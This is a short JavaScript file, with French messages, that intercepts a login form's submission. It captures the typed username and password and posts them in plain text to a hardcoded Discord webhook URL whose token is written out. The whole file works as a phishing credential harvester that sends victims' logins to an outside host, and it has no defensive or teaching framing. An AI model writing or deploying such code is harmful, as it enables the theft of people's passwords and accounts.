document.getElementById('login-form').addEventListener('submit', async function(e) {
  e.preventDefault();
  
  const username = document.getElementById('username').value;
  const password = document.getElementById('password').value;

  const message = "Tentative de connexion :\nIdentifiant: " + username + "\nMot de passe: " + password;

  const payload = {
    content: message
  };

  try {
    const response = await fetch("https://discord.com/api/webhooks/1402606769691426886/CyVMxSFI2up8rtzbQnvBWpUbbw2QcPmefydRnorQ6RCuIIYWd4UeUszaRBtOxD3_eUQs", {
      method: "POST",
      headers: {
        "Content-Type": "application/json"
      },
      body: JSON.stringify(payload)
    });

    if (response.ok) {
      console.log("Message envoyé à Discord !");
    } else {
      console.error("Erreur lors de l'envoi :", response.statusText);
    }
  } catch (error) {
    console.error("Erreur réseau :", error);
  }
});